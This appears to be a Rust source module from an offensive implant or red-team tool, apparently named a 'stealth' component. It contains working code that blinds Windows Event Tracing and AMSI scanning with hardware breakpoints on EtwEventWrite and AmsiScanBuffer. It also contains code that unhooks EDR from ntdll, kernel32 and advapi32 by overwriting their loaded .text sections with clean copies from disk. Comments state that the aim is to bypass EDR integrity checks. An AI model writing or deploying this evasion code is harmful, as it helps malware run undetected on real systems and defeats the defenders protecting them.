use windows_sys::Win32::Foundation::*;
use windows_sys::Win32::Storage::FileSystem::*;
use windows_sys::Win32::System::LibraryLoader::*;
use windows_sys::Win32::System::Memory::*;

use crate::stealth::layered_syscall::{set_hw_bp, HardwareBreakpoint};

/// Hardware breakpoint-based ETW bypass
/// Avoids patching memory directly to bypass EDR integrity checks
pub fn blind_etw() -> bool {
    unsafe {
        let ntdll = GetModuleHandleA(b"ntdll.dll\0".as_ptr());
        if ntdll == 0 { return false; }
        
        if let Some(addr) = GetProcAddress(ntdll, b"EtwEventWrite\0".as_ptr()) {
            // Set DR0 to EtwEventWrite
            set_hw_bp(HardwareBreakpoint::Dr0, addr as usize);
            return true;
        }
        false
    }
}

/// Hardware breakpoint-based AMSI bypass
pub fn blind_amsi() -> bool {
    unsafe {
        let amsi = LoadLibraryA(b"amsi.dll\0".as_ptr());
        if amsi == 0 { return false; }
        
        if let Some(addr) = GetProcAddress(amsi, b"AmsiScanBuffer\0".as_ptr()) {
            // Set DR1 to AmsiScanBuffer
            set_hw_bp(HardwareBreakpoint::Dr1, addr as usize);
            return true;
        }
        false
    }
}

/// Enhanced unhooking that unhooks multiple core DLLs, not just ntdll
pub fn unhook_core_dlls() -> bool {
    let dlls = ["ntdll.dll", "kernel32.dll", "advapi32.dll"];
    let mut all_ok = true;
    
    for dll in dlls {
        if !unhook_dll(dll) {
            all_ok = false;
        }
    }
    all_ok
}

fn unhook_dll(dll_name: &str) -> bool {
    unsafe {
        let sys = crate::utils::win32::get_system_dir();
        let path = format!("{}\\{}\0", sys, dll_name);

        let file = CreateFileA(
            path.as_ptr(),
            0x80000000, // GENERIC_READ
            1,          // FILE_SHARE_READ
            std::ptr::null(),
            3, // OPEN_EXISTING
            0,
            0,
        );
        if file == INVALID_HANDLE_VALUE { return false; }

        let mapping = CreateFileMappingA(
            file,
            std::ptr::null(),
            2, // PAGE_READONLY
            0,
            0,
            std::ptr::null(),
        );
        if mapping == 0 {
            CloseHandle(file);
            return false;
        }

        let view = MapViewOfFile(mapping, 4, 0, 0, 0); // FILE_MAP_READ
        if view.Value.is_null() {
            CloseHandle(mapping);
            CloseHandle(file);
            return false;
        }

        let mut dll_c_name = dll_name.to_string();
        dll_c_name.push('\0');
        let loaded = GetModuleHandleA(dll_c_name.as_ptr()) as *mut u8;
        
        if loaded.is_null() {
            UnmapViewOfFile(view);
            CloseHandle(mapping);
            CloseHandle(file);
            return false;
        }

        let e_lfanew = *(loaded.add(0x3C) as *const i32) as usize;
        let nt = loaded.add(e_lfanew);
        let sec_count = *(nt.add(6) as *const u16) as usize;
        let opt_sz = *(nt.add(20) as *const u16) as usize;
        let first_sec = nt.add(24 + opt_sz);

        for i in 0..sec_count {
            let sec = first_sec.add(i * 40);
            let name = std::slice::from_raw_parts(sec, 5);
            if name == b".text" {
                let vsz = *(sec.add(8) as *const u32) as usize;
                let va = *(sec.add(12) as *const u32) as usize;
                let raw = *(sec.add(20) as *const u32) as usize;
                let dst = loaded.add(va);
                let src = (view.Value as *const u8).add(raw);
                let mut old = 0u32;
                VirtualProtect(dst as _, vsz, PAGE_EXECUTE_READWRITE, &mut old);
                std::ptr::copy_nonoverlapping(src, dst, vsz);
                VirtualProtect(dst as _, vsz, old, &mut old);
                break;
            }
        }

        UnmapViewOfFile(view);
        CloseHandle(mapping);
        CloseHandle(file);
        true
    }
}
